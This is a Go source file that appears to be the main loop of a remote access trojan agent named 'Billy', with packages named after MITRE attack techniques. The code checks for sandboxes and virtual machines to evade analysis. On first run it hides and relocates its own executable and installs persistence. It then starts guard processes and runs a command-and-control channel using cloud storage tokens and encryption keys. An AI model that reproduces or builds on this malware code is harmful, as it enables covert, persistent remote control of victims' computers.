package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/config"
	"Billy/agent/internal/logger"
	"Billy/agent/internal/modcore"
	"Billy/agent/internal/modcore/registry"
	"Billy/pkg/constants"
	"Billy/pkg/controlChannel"
	"Billy/pkg/errs"
	"Billy/pkg/settings"
	"os"
	"path/filepath"
)

func Run() error {
	Virtualization := virtualization.New()
	Persistence := persistence.New()

	if !Virtualization.Check() {
		return errs.ErrRATSandBoxDetected
	}

	if !Persistence.CheckExists() {
		if err := selfInstalling(); err != nil {
			return err
		}
	} else {

		guardprocesses.New().BackgroundTasks()

		if err := initializeModules(); err != nil {
			return err
		}

		if err := runControlChannel(); err != nil {
			return err
		}
	}
	return nil
}

func selfInstalling() error {
	currentPath, _ := os.Executable()

	logger.Info("[*] Initial execution detected")

	logger.Info("[+] Stage 1 passed: Real machine confirmed")

	if err := masquerading.New().MigrateAndHide(currentPath); err != nil {
		return err
	}

	return persistence.New().Setup()
}

func runControlChannel() error {
	c, err := config.Load()
	if err != nil {
		return err
	}

	storage := c.CloudStorageFactory(constants.StorageRoot, c.CloudStorageToken)

	cc := c.ControlChannelFactory(c.ControlChannelToken)

	if err := registerCallbacksAndCommands(cc); err != nil {
		return err
	}

	if err := settings.Load(storage, filepath.Join(c.BranchPath, constants.BranchConfigFile), c.EncryptionKeys); err != nil {
		return err
	}

	logger.Info("Running control channel...")
	return cc.Run()
}

func registerCallbacksAndCommands(cc controlChannel.ControlChannel) error {

	for _, c := range registry.GetCommands() {
		cc.RegisterCommand(controlChannel.Command{
			Command: c.Command,
			Handler: c.Handler,
		})
	}

	for _, cb := range registry.GetCallbacks() {
		cc.RegisterCallback(controlChannel.Callback{
			Name:    cb.Name,
			Handler: cb.Handler,
		})
	}

	return nil
}

func initializeModules() error {
	modcore.RegisterModules()

	return nil
}
